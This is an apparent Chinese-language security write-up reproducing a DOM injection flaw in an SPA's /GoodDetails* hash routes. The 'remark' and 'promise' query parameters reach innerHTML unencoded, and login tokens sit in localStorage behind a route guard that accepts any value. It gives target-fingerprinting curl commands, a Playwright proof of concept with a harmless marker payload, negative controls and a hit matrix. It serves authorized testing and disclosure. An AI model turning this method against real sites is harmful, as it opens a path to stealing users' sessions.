# 自研 SPA 3.7.6：/GoodDetails* hash 路由 query → innerHTML（DOM 注入）

## 一句话
SPA 的详情页把 URL hash 查询参数 `remark` / `promise` 直接塞进 `innerHTML`，未做输出编码；URL 里的标签会被解析成真实 DOM 节点，构成可复现的 DOM 注入面。前端登录态（token + user JSON）明文存 localStorage，同源脚本可直接读走。

## 前置条件
1. 受害者浏览器已打开目标 SPA（理想情况已登录）。路由守卫 `requiresAuth` 只校验 `localStorage.token` 是否存在，任意值都能过，所以验证时无需真凭据。
2. 路由按 hash 加载：`<origin>/index.html#/<Route>?<params>`（参数必须放在 `#` 之后）。
3. 需带组件 setup 期强解引用的字面量参数，否则渲染中断、sink 不执行：
   - GoodDetails4：`three_day_freed`、`six_day_freed`、`thirty_day_freed`
   - GoodDetails5：`three_day_freed`、`six_day_freed`、`thirty_day_freed`、`sixty_day_freed`
   - GoodDetails2/3/6：`three_day_freed`、`six_day_freed`（GoodDetails6 另带 `thirty_day_freed` 更稳）

## Step 1 静态判据（1–2 个请求，先确认值得打）
```bash
curl -s https://<TARGET>/index.html | grep -oE 'js/(app|vendor)\.[0-9a-f]+\.js'
curl -s https://<TARGET>/js/1426.<hash>.js | head -c 6000
```
命中特征（webpack 混淆后）：
```
D=["innerHTML"]                              # 属性名表
var e=(0,s.yj)(),u=e.query                   # 数据源 = 路由 query
innerHTML:(0,i.SU)(u).remark                 # sink（同一写法另有 .promise）
```
本例线上 `/js/1426.9d74fb75.js` → 200 / 5003B / `application/javascript`。

## Step 2 动态验证（推荐零出网：本地托管精确产物）
```bash
# 1) 把线上 index.html 与其引用的 js/ 原样下载到 work/
# 2) 托管
cd work && python3 -m http.server 18095 --bind 127.0.0.1
```
```python
# 3) Playwright（headless chrome）
ctx = browser.new_context()
page = ctx.new_page()
# 全外域请求一律 204，保证 zero egress
page.route("**/*", lambda r: r.continue_() if "127.0.0.1" in r.request.url else r.fulfill(status=204))

page.goto("http://127.0.0.1:18095/index.html")
page.evaluate("localStorage.setItem('token','probe-token')")   # 守卫只查存在性
page.goto("http://127.0.0.1:18095/index.html#/GoodDetails4?"
          "three_day_freed=a,b&six_day_freed=c,d&thirty_day_freed=e,f"
          "&remark=%3Cb+id%3D%22zqmark19508%22%3EM%3C%2Fb%3E")
print(page.evaluate("""() => {
  const el = document.getElementById('zqmark19508');
  return el ? [el.tagName, el.parentElement.outerHTML] : null;
}"""))
```
**判据（阳性）**：
```
['B', '<div class="text-red"><b id="zqmark19508">M</b></div>']
```
即 `document.getElementById('zqmark19508')` 存在 —— 参数被当作 HTML 解析并材料化。

## Step 3 负面对照（必做，否则无法排除误报）
同路由改 `remark=zqmarkctl19508plain`（纯文本）→ 无 `id=zqmark19508` 元素，`div.text-red.textContent === "zqmarkctl19508plain"`。
这证明参数确实进入了那个 div，阳性差异来自 innerHTML 解析，而不是“本来就会渲染”。

## 命中矩阵（5 条路由，8 处逐条动态确认）
| 路由 | remark | promise |
|---|---|---|
| /GoodDetails4 | ✔ 生成元素 | ✔ 生成元素 |
| /GoodDetails5 | ✔ 生成元素 | ✘ 该 chunk 无此 sink |
| /GoodDetails6 | ✔ 生成元素 | ✔ 生成元素 |
| /GoodDetails2 | ✘ 无此 sink | ✔ 生成元素 |
| /GoodDetails3 | ✔ 生成元素 | ✔ 生成元素 |

静态 sink 表与动态结果逐一对齐 —— 阴性项同样要跑，否则容易把“没这个 sink”误报成“注入成功”。

## 定级依据与边界
- 登录成功回调（app 主包）：
  `onSuccess:function(n){sessionStorage.clear(),localStorage.setItem("user",JSON.stringify(n)),localStorage.setItem("token",n.Token),…}`
- 路由守卫与多个 chunk 读 `localStorage.getItem("token")`。守卫仅判断存在性，任意值放行。
- 因此：**DOM 注入 = 实锤**（已复现）；同一源内脚本可读 token/user = 静态确定的结构性事实；**真实受害会话凭据外带 + 后端权限面 = 未实测**（后端 API 主机在授权范围外），对外表述不要写成“已接管账号/已动资金”。

## 常见失败原因
1. 漏掉 setup 期强解引用参数（`three_day_freed` 等）→ 路由渲染抛错，sink 永不执行 → 假阴性。先补齐参数再判。
2. 把参数放在 `?` 而不是 `#` 之后，或没 URL-encode（`<`→`%3C`、`"`→`%22`、空格用 `+`）。
3. 只测一个路由 + 不做文本对照 → 无法区分“HTML 解析”与“纯文本渲染”。
4. 直接对线上做动态注入：外域 API 请求会混入、可能写生产数据；优先本地精确产物 + 全外域 204。
5. 线上产物已重新构建：chunk 文件名 hash 会变，按 index.html 里的真实引用名去取，别写死。

## 证据位置（本次）
线上流量快照确认 chunk 200/5003B；本地复现产物与截图见 `/opt/artex/data/tasks/213/i19508/`（`run3.json`、`static_snip.txt`、`hit_*.png`）。
